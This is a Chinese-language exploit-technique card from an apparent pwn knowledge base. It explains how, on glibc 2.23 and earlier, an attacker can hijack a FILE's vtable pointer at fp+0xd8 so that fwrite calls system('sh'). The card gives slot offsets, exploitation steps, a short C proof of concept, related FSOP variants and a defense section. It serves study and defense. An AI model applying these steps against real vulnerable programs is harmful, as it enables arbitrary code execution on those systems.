---
id: binary-pwn-heap-io-file-vtable-hijack-fake-vtable-io-jump-t
title: glibc ≤2.23 IO_FILE vtable 劫持基础：改 FILE->vtable(fp+0xd8) 指向可控假 _IO_jump_t，在 fwrite/fread/fclose 会调用的槽位填 system，首参 FILE 即命令串
type: scenario
domain: binary
path: binary/pwn/heap
technique: io-file-vtable-hijack-fake-vtable-slot-system
tags:
- pwn
- heap
- fsop
- vtable
- io-file
- io-jump-t
- glibc-2.23
- hijack
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1304
  verified_at: '2026-12-15T18:33:13+08:00'
  notes: 已对照原文（含全部 12 张图，08/10/11 读 img_small 缩放版）核对：stdin 结构体与 vtable=__GI__IO_file_jumps(01,02)、__GI__IO_file_jumps 19 槽(02)、_IO_list_all→stderr→stdout→stdin→0 链(03-07)、vmmap 中 0x200000 匿名 mmap 块紧贴 libc(08)、unsorted bin attack 后 _IO_list_all=main_arena+88(09)、_chain=0x7db700(10,11)、伪造 FILE 的 _mode=0/_IO_write_ptr>_IO_write_base/vtable=0x7db7e0 且全槽=__libc_system(11,12) 均与截图一致。fp+0xd8 的 vtable 偏移与 fake_vtable[7]=xsputn 的 ctf-wiki demo PoC 已核对；fread/fwrite/fclose→vtable 槽位映射与原文总结一致。原文示例赛事名未写入卡片任何字段（已 grep 确认），仅 staging notes 记录。非组件类、无 affected_versions（原文仅作 glibc ≤2.23 与 2.24+ vtable check 的边界说明，非组件版本），无 sources 字段，domain=binary 与 path=binary/pwn/heap 一致。dedup 复核 top 候选均为 vtable/FSOP 专项变体（_IO_str_jumps 绕过、stdout 原地改、house-of-some、glibc 2.29 fclose 等），非同链。
url: /docs/binary/pwn/heap/binary-pwn-heap-io-file-vtable-hijack-fake-vtable-io-jump-t/
draft: false
kb_aliases:
- vtable 劫持
- fake vtable
- _IO_FILE_plus vtable
- IO_FILE vtable 劫持
- _IO_jump_t 伪造
- fwrite xsputn system
- fp+0xd8 vtable
---

## 一句话结论

glibc 2.23 及之前没有 `_IO_vtable_check`：`_IO_FILE_plus` 末尾的 `vtable`（`fp+0xd8`，指向 `_IO_jump_t` 函数表）是所有 IO 函数虚调用的入口。只要能把 FILE 的 vtable 改成指向可控内存里的假表，并在将被调用的槽位（如 `fwrite` 走的 `__xsputn` = 表 +0x38 = `fake_vtable[7]`）填上 `system`，再把 FILE 开头写成 `sh\0`，调用 `fwrite` 即 `system(fp)` = `system("sh")` 劫持执行流。

## 原理

- **结构与 vtable**：`struct _IO_FILE_plus { _IO_FILE file; const struct _IO_jump_t *vtable; }`。`_IO_jump_t` 有 19 个函数指针：`__dummy, __dummy2, __finish, __overflow, __underflow, __uflow, __pbackfail, __xsputn, __xsgetn, __seekoff, __seekpos, __setbuf, __sync, __doallocate, __read, __write, __seek, __close, __stat, __showmanyc, __imbue`（64 位下 `__finish` 在 +0x10、`__overflow` +0x18、`__xsputn` +0x38、`__xsgetn` +0x40、`__close` +0x88）。`printf` 的 stdin 的 vtable 就是 `__GI__IO_file_jumps`。
- **劫持机制**：如果能够控制 FILE 结构体，把 vtable 指针改成指向可控内存并构造好假 `_IO_jump_t`，再通过调用对应 IO 函数触发 vtable 中的函数指针，即可劫持程序执行流。两种方式：改已有 FILE 的 vtable 字段、或伪造整个 FILE 结构体（FSOP 场景）。
- **IO 函数 → vtable 槽位（原文总结）**：
  - `fopen`：只分配 FILE 结构，不调 vtable。
  - `fread`：`_IO_sgetn → __xsgetn`（`_IO_file_xsgetn`）；`_IO_doallocbuf → __doallocate`；`__doallocate → __stat`；`__underflow → _IO_new_file_underflow`；其内部再经 `__read` 做 read 系统调用。
  - `fwrite`：`_IO_fwrite → __xsputn`（`_IO_new_file_xsputn`，槽 +0x38）；→ `_IO_new_file_overflow`（`__overflow`）；→ `__doallocate/__stat`；`new_do_write` 的 `_IO_SYSWRITE → __write` 做 write 系统调用。
  - `fclose`：`_IO_do_write` 会调 vtable；`_IO_SYSCLOSE → __close`；`_IO_FINISH → __finish`。
- **为什么 system 收到的参数是 FILE**：`_IO_xsputn_t(FILE*, const void*, size_t)` 的第一个参数就是 FILE 指针，所以把 fp 起始字节写成 `"sh\0"`/`"/bin/sh"`，`__xsputn` 槽被换成 system 后调用即 `system(fp)`。
- **版本边界**：glibc 2.23 及之前可用；2.24 起加入 `_IO_vtable_check`，vtable 指针必须在 `__libc_IO_vtables` 段内，伪造堆上 vtable 会被拒绝（绕过见 `_IO_str_jumps` 等）。

## 触发条件

- glibc ≤ 2.23（无 vtable 校验）；程序会调用 `fwrite`/`fread`/`fclose` 等走 vtable 的 IO 函数。
- 存在可控制 FILE 结构体（堆溢出 / 任意写 / UAF / 重叠堆块）并把 `fp+0xd8` 的 vtable 指向可控内存的原语。
- 已泄露 libc（`system` 地址）且有一块可写可控内存存放假 `_IO_jump_t`。

## 利用步骤

1. 准备：`fp = fopen("123.txt","rw"); fake_vtable = malloc(0x40);`
2. 改 vtable 指针：`*(long long*)((long long)fp + 0xd8) = (long long)fake_vtable;`
3. 假表对应槽填 system：若走 `fwrite` → 占 `__xsputn` 槽（表偏移 0x38，即 `fake_vtable[7]`）；若走 `fread` → `__xsgetn`（+0x40）；`fclose` → `__finish`/`__close`。
4. 把 FILE 开头写成命令串：`memcpy(fp, "sh", 3)`。
5. 触发：`fwrite("hi", 2, 1, fp)` → `__xsputn(fp, ...)` → `system("sh")`。
6. 若劫持的是 FSOP 的 `_IO_flush_all_lockp` 路径，则改槽为 `__overflow`（+0x18）并在 `_IO_list_all` 链表节点上触发（见 House of Orange）。

## PoC

```c
#define system_ptr 0x7ffff7a52390;   // 示例 system 地址

int main(void)
{
    FILE *fp;
    long long *vtable_addr, *fake_vtable;

    fp = fopen("123.txt", "rw");
    fake_vtable = malloc(0x40);

    vtable_addr = (long long *)((long long)fp + 0xd8);   // vtable offset
    vtable_addr[0] = (long long)fake_vtable;

    memcpy(fp, "sh", 3);

    fake_vtable[7] = system_ptr;   // xsputn 槽 (+0x38)

    fwrite("hi", 2, 1, fp);
}
```

## 变体与关联

- **FSOP / House of Orange**：伪造整个 FILE 挂在 `_IO_list_all` 上，靠 `_IO_flush_all_lockp`（abort→malloc_printerr→__libc_message→abort、exit、main 返回 都会走到）在条件 `fp->_mode <= 0 && _IO_write_ptr > _IO_write_base`（或 wide_data 分支）成立时调 `_IO_OVERFLOW`（vtable+0x18）→ 见 `binary-pwn-heap-house-of-orange-unsortedbin-io-list-all-fsop-system`、`binary-pwn-heap-house-of-orange-topchunk-fsop-io-list-all-system`。
- **2.24+ vtable 校验绕过**：`binary-pwn-heap-io-str-jumps-finish-free-buffer-system`（`_IO_str_jumps` 错位 `__finish`）。
- **原地改 stdout 的 vtable 变体**：`binary-pwn-heap-stdout-inplace-vtable-xsputn-save-base-system`（vtable=stdout+0x10 命中 `_IO_save_base`）。
- **边界**：2.24+ 直接伪造 vtable 被 `_IO_vtable_check` 拒绝；不可控 FILE 或不能写 vtable 指针；无 libc 泄露。

## 检测与防御

- 使用 glibc ≥ 2.24（启用 `_IO_vtable_check` / `_IO_vtables` 段只读）；全 RELRO；避免把 FILE 结构放在可被溢出的堆区。
- 检测：堆溢出/UAF 后 FILE 结构的 vtable 指针被改写、指向非 `__libc_IO_vtables` 段；进程异常在 `fwrite/fread/fclose` 虚调用处崩溃可作为线索。
